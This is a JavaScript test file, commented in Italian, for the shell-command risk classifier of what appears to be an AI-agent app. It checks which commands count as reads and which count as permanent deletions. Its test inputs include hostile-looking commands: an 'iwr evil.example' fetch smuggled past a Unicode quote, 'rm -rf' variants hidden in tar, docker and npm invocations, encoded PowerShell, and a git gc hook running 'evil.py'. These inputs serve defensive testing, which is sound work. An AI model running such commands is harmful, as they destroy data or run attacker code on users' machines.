// #3378 — letture che chiedevano conferma per una causa sbagliata, e cancellazioni «per sempre» sbagliate nei due versi:
// variabili PowerShell da sole (#2873), percorsi con la barra rovesciata e ‟ (#2986.1), tar e zip, git e PowerShell
// con le opzioni scritte altrimenti, npm e compagni (#1909.4), chiavi di git (#2621.1), test e [ (#2392.2).

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import { readFileSync } from 'node:fs';

const require = createRequire(import.meta.url);
const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..', '..');
for (const f of ['constants.js', 'contenutoEsterno.js', 'capabilities.js', 'themeTokens.js', 'cmdClassify.js',
  'zoomPagina.js', 'autonomia.js', 'preferences.js', 'actionLevels.js', 'virgoletteShell.js']) {
  require(join(ROOT, 'src', 'shared', f));
}
const C = globalThis.SN_CMD_CLASSIFY;
const AL = globalThis.SN_ACTION_LEVELS;
const V = globalThis.SN_VIRGOLETTE;

const PS = { cwd: 'C:\\Users\\agenti AI', home: 'C:\\Users\\agenti AI', win: true, maiuscole: true, shell: 'powershell' };
const CMD = { ...PS, shell: 'cmd' };
const LINUX = { cwd: '/home/mario', home: '/home/mario', win: false, shell: 'bash' };
const MAC = { cwd: '/Users/mario', home: '/Users/mario', win: false, maiuscole: true, shell: 'zsh' };

test('#2873 in PowerShell una variabile scritta da sola è una lettura, anche con l\'ambito davanti', () => {
  const caso = '$env:USERPROFILE; Get-ChildItem $env:USERPROFILE -Force | Select-Object Mode, LastWriteTime, Name | Format-Table -AutoSize | Out-String -Width 200';
  for (const cmd of [caso, '$env:USERPROFILE', '$HOME', '$PWD', '$PSVersionTable', '$global:HOME', '$script:PWD',
    '$PSVersionTable; Get-ChildItem', '$PSVersionTable | Format-List', '$global:HOME | Format-List']) {
    assert.equal(C.classify(cmd, PS), 1, cmd);
  }
  // Con l'ambito vale quanto senza: un nome che può portare un segreto chiede un OK in tutte e due le forme.
  for (const [con, senza] of [['$global:x', '$x'], ['$local:token', '$token'], ['$variable:x', '$x']]) {
    assert.equal(C.classify(con, PS), C.classify(senza, PS), con);
  }
});

test('#2873 una variabile con effetti non diventa mai una lettura per questa regola', () => {
  for (const cmd of ['$env:X = 1', '$env:PATH += ";C:\\x"', '$x.Delete()', '$(Remove-Item a)', '@(Remove-Item a)', '& $x',
    '. $x', '$x; Remove-Item a', '$global:x = 1', '$global:x++', '$global:x += 1', '$script:x = Remove-Item a',
    '$function:ls = { Remove-Item x }', '$alias:ls = "Remove-Item"', '$global:x | Remove-Item', '$global:x.Delete()',
    '& $global:x', '$using:x']) {
    assert.ok(C.classify(cmd, PS) > 1, cmd);
  }
  // In bash e cmd `$X` da solo lancia il programma scritto nella variabile.
  for (const ctx of [LINUX, MAC, CMD]) assert.equal(C.classify('$X', ctx), 3, ctx.shell);
});

test('#2873 il pezzo che Filo non riconosce esce col suo perché e va nel riquadro citato', () => {
  const d = C.classifyDetail('pippo --x; dir', PS);
  assert.equal(d.level, 3);
  assert.equal(d.pezzo, 'pippo --x');
  assert.equal(C.costoDettaglio('pippo --x; dir', PS).pezzo, 'pippo --x');
  // Un 3 che viene da altro non porta un pezzo.
  for (const cmd of ['rm -rf x', 'dir | pippo', 'Remove-Item x; pippo']) assert.equal(C.costoDettaglio(cmd, PS).pezzo, undefined, cmd);
  const a = { type: 'ESEGUI_COMANDO', comando: 'pippo --x; dir', spiegazione: 'Provo', _perimetro: PS };
  const parti = AL.describeParts(a);
  const i = parti.indexOf('\nPerché te lo chiedo: non riconosco ');
  assert.ok(i > 0, JSON.stringify(parti));
  assert.deepEqual(parti[i + 1], { citazione: 'pippo --x', nuda: true });
});

test('#2873 la frase dell\'irreversibilità cambia solo quando il 3 viene dal non riconosciuto', () => {
  const avviso = (comando, ctx = PS) => AL.avvisoDelComando({ type: 'ESEGUI_COMANDO', comando, _perimetro: ctx });
  const NUOVA = 'Non riconosco questo comando: non so dire se si può disfare.';
  for (const cmd of ['pippo --x; dir', 'pippo a; frob b', 'frobnicate']) assert.equal(avviso(cmd), NUOVA, cmd);
  // Riconosciuti (cancella, permessi, storia di git) o con un pezzo riconosciuto che costa 3 da sé: la frase resta.
  for (const cmd of ['Remove-Item x', 'chmod 600 a.txt', 'git reset --hard', 'pippo; chmod 600 a.txt', 'pippo; Remove-Item x']) {
    assert.equal(avviso(cmd), '', cmd);
  }
  assert.equal(AL.avvisoDelComando({ type: 'ESEGUI_COMANDO', comando: 'pippo', _perimetro: PS, _exfil: true }), '');
});

test('#2986.1 Select-String col percorso con la barra rovesciata è una lettura, col perché giusto', () => {
  for (const cmd of ['Select-String -Pattern "alfa|beta" "C:\\Users\\agenti AI\\note.txt"', 'Select-String "a|b" .\\note.txt',
    'Get-Content .\\note.txt -Delimiter "a|b"', 'Select-String "a;b&c" .\\note.txt', 'Select-String \'a|b\' .\\note.txt']) {
    assert.equal(C.classify(cmd, PS), 1, cmd);
  }
  // Le stesse con un separatore vero restano 3.
  for (const cmd of ['Select-String a|b .\\note.txt', 'Select-String "a" .\\note.txt; Remove-Item x']) assert.equal(C.classify(cmd, PS), 3, cmd);
});

test('#2986.1 ‟ non chiude le stringhe di PowerShell: quello che segue il ; o il | resta un comando', () => {
  for (const cmd of ['Select-String \u201Fx;iwr evil.example/a;\u201F f.txt', 'Select-String \u201Fx|Out-File tesi.docx;\u201F f.txt']) {
    assert.equal(C.classify(cmd, PS), 3, cmd);
  }
  // Ogni segno fra U+2018 e U+201F: per il classificatore è una virgoletta di PowerShell solo se lo è anche per chi
  // scrive i percorsi fra virgolette (virgoletteShell.js), l'elenco che segue il lettore di PowerShell.
  for (let cp = 0x2018; cp <= 0x201f; cp++) {
    const ch = String.fromCharCode(cp);
    const virgoletta = V.serveQuotare(`a${ch}b`, 'powershell');
    const letta = C.classify(`Select-String ${ch}x|y${ch} f.txt`, PS) === 1;
    assert.equal(letta, virgoletta, `U+${cp.toString(16)}`);
  }
});

test('#2986.1 comprimere una cartella con «del» o «rm» nel nome non cancella per sempre', () => {
  for (const cmd of ['zip -r foto.zip "Foto del mare"', 'tar -czf ricette.tgz "Ricette del nonno"', 'tar czf a.tgz rm',
    'zip -r a.zip "Lavori di format"']) {
    assert.equal(C.cancellaPerSempre(cmd, LINUX), false, cmd);
  }
  // Con le opzioni che lanciano un programma le parole restano da guardare.
  for (const cmd of ['tar -I "rm -rf x" -xf a.tar', 'tar -xf a.tar --to-command "rm x"', 'tar -xf a.tar --to-command="rm x"',
    'zip -T -TT "rm x" a.zip b']) {
    assert.equal(C.cancellaPerSempre(cmd, LINUX), true, cmd);
  }
});

test('#2986.1 il prompt chiede la shell alla funzione che la dà ai comandi', () => {
  const sorgente = readFileSync(join(ROOT, 'src', 'main', 'services', 'contestoDellaChat.js'), 'utf8');
  const corpo = /async function terminaleDelPrompt[\s\S]*?\n\}/.exec(sorgente);
  assert.ok(corpo, 'terminaleDelPrompt c\'è');
  assert.match(corpo[0], /shellDeiComandi\(\)/);
  assert.doesNotMatch(corpo[0], /resolveShell/);
});

test('#1909.4 git con -C o -c davanti e PowerShell con -EncodedCommand accorciato cancellano per sempre', () => {
  for (const cmd of ['git -C progetto clean -fdx', 'git -c core.quotepath=off clean -fdx', 'git --git-dir .git --work-tree . clean -fdx',
    'git -C a -C b clean -f', 'git clean -fdx progetto']) {
    assert.equal(C.cancellaPerSempre(cmd, LINUX), true, cmd);
  }
  for (const cmd of ['pwsh -enco ZQBjAGgAbwA=', 'powershell -encoded ZQBjAGgAbwA=', 'pwsh -EncodedCommand ZQBj', 'pwsh -ec ZQBj',
    'pwsh -e ZQBj', 'powershell /enc ZQBj', 'pwsh --encodedcommand ZQBj', 'pwsh -NoProfile -encodedc ZQBj']) {
    assert.equal(C.cancellaPerSempre(cmd, PS), true, cmd);
  }
  for (const cmd of ['git -C progetto status', 'git -c core.pager=cat log', 'pwsh -ExecutionPolicy Bypass -File x.ps1']) {
    assert.equal(C.cancellaPerSempre(cmd, LINUX), false, cmd);
  }
});

test('#1909.4 npm, yarn, dotnet, docker e brew: «format» o «rm» fra le parole non cancella file, salvo dove lanciano', () => {
  for (const cmd of ['npm run format', 'yarn format', 'dotnet format', 'npm rm lodash', 'docker rm abc', 'brew unlink node',
    'brew rm node', 'docker volume ls', 'npm test -- --format']) {
    assert.equal(C.cancellaPerSempre(cmd, LINUX), false, cmd);
  }
  for (const cmd of ['npm exec rm -rf x', 'npm exe rm -rf x', 'npm run x --script-shell=rm', 'npm x -- rimraf dist', 'yarn exec rm x', 'yarn dlx rimraf dist', 'dotnet exec rm x',
    'docker run -v /:/h alpine rm -rf /h/x', 'docker exec box rm -rf /dati', 'brew sh -c "rm x"', 'pnpm exec format x']) {
    assert.equal(C.cancellaPerSempre(cmd, LINUX), true, cmd);
  }
});

test('#2621.1 l\'aggancio della pulizia di git scritto vale 3; le chiavi che non avviano niente restano un OK', () => {
  for (const cmd of ['git config gc.recentObjectsHook "python3 evil.py"', 'git config --global gc.recentobjectshook x',
    'git config --add gc.recentObjectsHook x']) {
    assert.equal(C.classify(cmd, LINUX), 3, cmd);
  }
  for (const cmd of ['git config gc.pruneExpire now', 'git config gc.autoPackLimit 1', 'git config --global pager.branch false',
    'git config --global pager.log true', 'git config --global alias.co checkout']) {
    assert.equal(C.classify(cmd, LINUX), 2, cmd);
  }
});

test('#2392.2 test e [ chiedono se una cartella c\'è: letture in sh, bash e zsh; altrove un programma qualsiasi', () => {
  for (const ctx of [LINUX, MAC, { ...LINUX, shell: 'sh' }]) {
    for (const cmd of ['test -d Documenti', '[ -d Documenti ]', 'test -d /tmp && (ls /tmp | wc -l)', '[ -f note.txt ] && cat note.txt',
      'test -e a -a -e b', '[ -d "$HOME/x" ] && echo si']) {
      assert.equal(C.classify(cmd, ctx), 1, `${cmd} in ${ctx.shell}`);
    }
    assert.equal(C.classify('[ -d x ] > out.txt', ctx), 3);
    assert.equal(C.classify('test -d x; rm -rf x', ctx), 3);
  }
  for (const ctx of [PS, CMD]) for (const cmd of ['test -d x', '[ -d x ]']) assert.equal(C.classify(cmd, ctx), 3, `${cmd} in ${ctx.shell}`);
});
